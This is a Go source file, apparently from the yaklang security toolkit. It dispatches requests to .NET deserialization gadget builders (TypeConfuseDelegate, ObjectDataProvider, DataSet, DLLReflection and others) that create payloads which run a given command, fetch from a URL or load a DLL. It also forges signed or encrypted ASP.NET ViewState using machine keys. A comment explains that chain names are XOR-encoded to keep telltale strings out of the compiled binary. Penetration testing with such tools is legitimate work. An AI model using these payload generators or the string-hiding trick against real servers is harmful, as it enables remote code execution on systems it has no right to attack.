package dotnet

import (
	"encoding/json"
	"fmt"
	"sort"
	"strings"

	"github.com/yaklang/yaklang/common/gadget"
)

// chainMetadata is the on-disk chain definition. Names, aliases,
// descriptions and params live in the XOR-encoded archive; Generator is a
// numeric dispatch ID so no chain-name string literal is compiled into Go.
type chainMetadata struct {
	gadget.ChainSpec
	Generator int `json:"generator"`
}

// Generator dispatch IDs. Keep these in sync with static/chains.json order.
const (
	genTypeConfuseDelegate = iota
	genTextFormattingRunProperties
	genWindowsIdentity
	genClaimsPrincipal
	genObjectDataProvider
	genDataSet
	genDataSetTypeSpoof
	genDataSetXMLDiffGram
	genObjectRef
	genVeeamCryptoKeyInfo
	genDLLReflection
	genAxHostStateDLL
)

// chainSpecs loads chain metadata (names, aliases, descriptions, params and
// formatters) from the XOR-encoded static resource archive.
func chainSpecs() []chainMetadata {
	raw, err := readResource("chains.json")
	if err != nil {
		panic(fmt.Sprintf("dotnet: read chains.json failed: %v", err))
	}
	var specs []chainMetadata
	if err := json.Unmarshal(raw, &specs); err != nil {
		panic(fmt.Sprintf("dotnet: parse chains.json failed: %v", err))
	}
	return specs
}

// provider implements gadget.Provider and gadget.ViewStateWrapper for the .NET package.
type provider struct {
	entries []chainMetadata
	byName  map[string]int
}

var (
	_ gadget.Provider         = (*provider)(nil)
	_ gadget.ViewStateWrapper = (*provider)(nil)
)

// NewProvider returns the .NET gadget provider.
func NewProvider() gadget.Provider {
	return newProvider()
}

func newProvider() *provider {
	rawSpecs := chainSpecs()
	p := &provider{
		entries: make([]chainMetadata, len(rawSpecs)),
		byName:  make(map[string]int, len(rawSpecs)*3),
	}
	for idx, raw := range rawSpecs {
		// Deep-copy the spec and expose the optional formatter as a trailing
		// positional parameter, so legacy calls such as
		// `CreateDataSet cmd "/c calc" SOAPFormatter` keep working through
		// the CLI positional fallback.
		spec := cloneChainSpec(raw.ChainSpec)
		if len(spec.Formatters) > 0 {
			spec.Params = append(spec.Params, gadget.ParamSpec{
				Name:    "Formatter",
				Desc:    "Serialization formatter (defaults to the first supported formatter)",
				Kind:    gadget.ParamString,
				Default: spec.Formatters[0],
			})
		}
		p.entries[idx] = chainMetadata{ChainSpec: spec, Generator: raw.Generator}

		p.byName[gadget.NormalizeName(spec.Name)] = idx
		// The upstream/pre-refactor API exposed every gadget as Create<Name>
		// (for example CreateTypeConfuseDelegate); accept both spellings.
		p.byName[gadget.NormalizeName("Create"+spec.Name)] = idx
		for _, alias := range spec.Aliases {
			key := gadget.NormalizeName(alias)
			if _, exists := p.byName[key]; !exists {
				p.byName[key] = idx
			}
		}
	}

	return p
}

// cloneChainSpec deep-copies every slice so callers cannot mutate provider
// state through List/Get results.
func cloneChainSpec(spec gadget.ChainSpec) gadget.ChainSpec {
	spec.Aliases = append([]string(nil), spec.Aliases...)
	spec.Params = append([]gadget.ParamSpec(nil), spec.Params...)
	spec.Formatters = append([]string(nil), spec.Formatters...)
	return spec
}

// Lang returns the canonical language name.
func (p *provider) Lang() string { return "dotnet" }

// Aliases returns alternative names callers may use for this provider.
func (p *provider) Aliases() []string { return []string{"net", "csharp", "aspx"} }

// List returns a deep copy of all registered chain specifications.
func (p *provider) List() []gadget.ChainSpec {
	out := make([]gadget.ChainSpec, len(p.entries))
	for i, entry := range p.entries {
		out[i] = cloneChainSpec(entry.ChainSpec)
	}
	return out
}

// Get looks up a chain specification by forgiving name.
func (p *provider) Get(name string) (gadget.ChainSpec, bool) {
	idx, ok := p.byName[gadget.NormalizeName(name)]
	if !ok {
		return gadget.ChainSpec{}, false
	}

	return cloneChainSpec(p.entries[idx].ChainSpec), true
}

func (p *provider) resolveFormatter(spec gadget.ChainSpec, formatter string) (string, error) {
	if len(spec.Formatters) == 0 {
		return "", fmt.Errorf("dotnet: gadget %q does not declare any formatter", spec.Name)
	}
	if formatter == "" {
		return spec.Formatters[0], nil
	}

	key := gadget.NormalizeName(formatter)
	for _, supported := range spec.Formatters {
		if gadget.NormalizeName(supported) == key {
			return supported, nil
		}
	}

	return "", fmt.Errorf("dotnet: gadget %q does not support formatter %q (supported: %s)", spec.Name, formatter, strings.Join(spec.Formatters, ", "))
}

func positionalArg(req *gadget.Request, idx int) string {
	if idx < 0 || idx >= len(req.Args) {
		return ""
	}

	return req.Args[idx]
}

func missingParam(spec gadget.ChainSpec, name string) error {
	names := make([]string, 0, len(spec.Params))
	for _, param := range spec.Params {
		names = append(names, param.Name)
	}

	return fmt.Errorf("dotnet: gadget %q requires parameter %q (expected parameters: %s)", spec.Name, name, strings.Join(names, ", "))
}

// Generate builds a payload for the named gadget using req.
func (p *provider) Generate(name string, req *gadget.Request) ([]byte, error) {
	if req == nil {
		return nil, fmt.Errorf("dotnet: nil request for gadget %q", name)
	}

	spec, ok := p.Get(name)
	if !ok {
		names := make([]string, 0, len(p.entries))
		for _, entry := range p.entries {
			names = append(names, entry.Name)
		}
		sort.Strings(names)

		return nil, fmt.Errorf("dotnet: unknown gadget %q (available: %s)", name, strings.Join(names, ", "))
	}
	generator := p.entries[p.byName[gadget.NormalizeName(name)]].Generator

	formatter, err := p.resolveFormatter(spec, req.Formatter)
	if err != nil {
		return nil, err
	}

	command := func() (string, string, error) {
		program := req.Program
		if program == "" {
			program = positionalArg(req, 0)
		}
		if program == "" {
			return "", "", missingParam(spec, "Program")
		}

		programArg := req.ProgramArg
		if programArg == "" {
			programArg = positionalArg(req, 1)
		}

		return program, programArg, nil
	}

	url := func() (string, error) {
		value := req.URL
		if value == "" {
			value = positionalArg(req, 0)
		}
		if value == "" {
			return "", missingParam(spec, "URL")
		}

		return value, nil
	}

	data := func() ([]byte, error) {
		if len(req.Data) == 0 {
			return nil, missingParam(spec, "Data")
		}

		return req.Data, nil
	}

	var (
		payload string
	)
	switch generator {
	case genTypeConfuseDelegate:
		program, programArg, err := command()
		if err != nil {
			return nil, err
		}
		payload, err = CreateTypeConfuseDelegate(program, programArg, formatter)
		if err != nil {
			return nil, err
		}
	case genTextFormattingRunProperties:
		program, programArg, err := command()
		if err != nil {
			return nil, err
		}
		payload, err = CreateTextFormattingRunProperties(program, programArg, formatter)
		if err != nil {
			return nil, err
		}
	case genWindowsIdentity:
		program, programArg, err := command()
		if err != nil {
			return nil, err
		}
		payload, err = CreateWindowsIdentity(program, programArg, formatter)
		if err != nil {
			return nil, err
		}
	case genClaimsPrincipal:
		program, programArg, err := command()
		if err != nil {
			return nil, err
		}
		payload, err = CreateClaimsPrincipal(program, programArg, formatter)
		if err != nil {
			return nil, err
		}
	case genObjectDataProvider:
		program, programArg, err := command()
		if err != nil {
			return nil, err
		}
		payload, err = CreateObjectDataProvider(program, programArg, formatter)
		if err != nil {
			return nil, err
		}
	case genDataSet:
		program, programArg, err := command()
		if err != nil {
			return nil, err
		}
		payload, err = CreateDataSet(program, programArg, formatter)
		if err != nil {
			return nil, err
		}
	case genDataSetTypeSpoof:
		program, programArg, err := command()
		if err != nil {
			return nil, err
		}
		payload, err = CreateDataSetTypeSpoof(program, programArg, formatter)
		if err != nil {
			return nil, err
		}
	case genDataSetXMLDiffGram:
		raw, err := data()
		if err != nil {
			return nil, err
		}
		payload, err = CreateDataSetXMLDiffGram(string(raw))
		if err != nil {
			return nil, err
		}
	case genObjectRef:
		value, err := url()
		if err != nil {
			return nil, err
		}
		payload, err = CreateObjectRef(value, formatter)
		if err != nil {
			return nil, err
		}
	case genVeeamCryptoKeyInfo:
		value, err := url()
		if err != nil {
			return nil, err
		}
		payload, err = CreateVeeamCryptoKeyInfo(value, formatter)
		if err != nil {
			return nil, err
		}
	case genDLLReflection:
		raw, err := data()
		if err != nil {
			return nil, err
		}
		payload, err = CreateDLLReflection(raw, formatter)
		if err != nil {
			return nil, err
		}
	case genAxHostStateDLL:
		raw, err := data()
		if err != nil {
			return nil, err
		}
		payload, err = CreateAxHostStateDLL(raw, formatter)
		if err != nil {
			return nil, err
		}
	default:
		return nil, fmt.Errorf("dotnet: gadget %q is registered without a generator", spec.Name)
	}

	return []byte(payload), nil
}

// WrapViewState signs (legacy machineKey mode) or encrypts (modern Protect mode) an ASP.NET ViewState payload.
func (p *provider) WrapViewState(req *gadget.ViewStateRequest) (string, error) {
	if req == nil {
		return "", fmt.Errorf("dotnet: nil ViewState request")
	}
	if req.ValidationKey == "" {
		return "", fmt.Errorf("dotnet: ViewState validation key is required")
	}

	if req.DecryptionKey == "" {
		if req.Generator == "" {
			return "", fmt.Errorf("dotnet: ViewState generator is required for legacy MAC mode")
		}

		validationAlg := req.ValidationAlg
		if validationAlg == "" {
			validationAlg = "sha256"
		}

		return CreateViewstatePayloadWithAlg(string(req.Payload), req.ValidationKey, req.Generator, validationAlg)
	}

	if req.WebPath == "" {
		return "", fmt.Errorf("dotnet: ViewState web path is required for Protect mode")
	}

	validationAlg := req.ValidationAlg
	if validationAlg == "" {
		validationAlg = "sha256"
	}
	encryptionAlg := req.EncryptionAlg
	if encryptionAlg == "" {
		encryptionAlg = "aes"
	}

	return Protect(req.DecryptionKey, req.ValidationKey, validationAlg, encryptionAlg, req.WebPath, req.Payload)
}
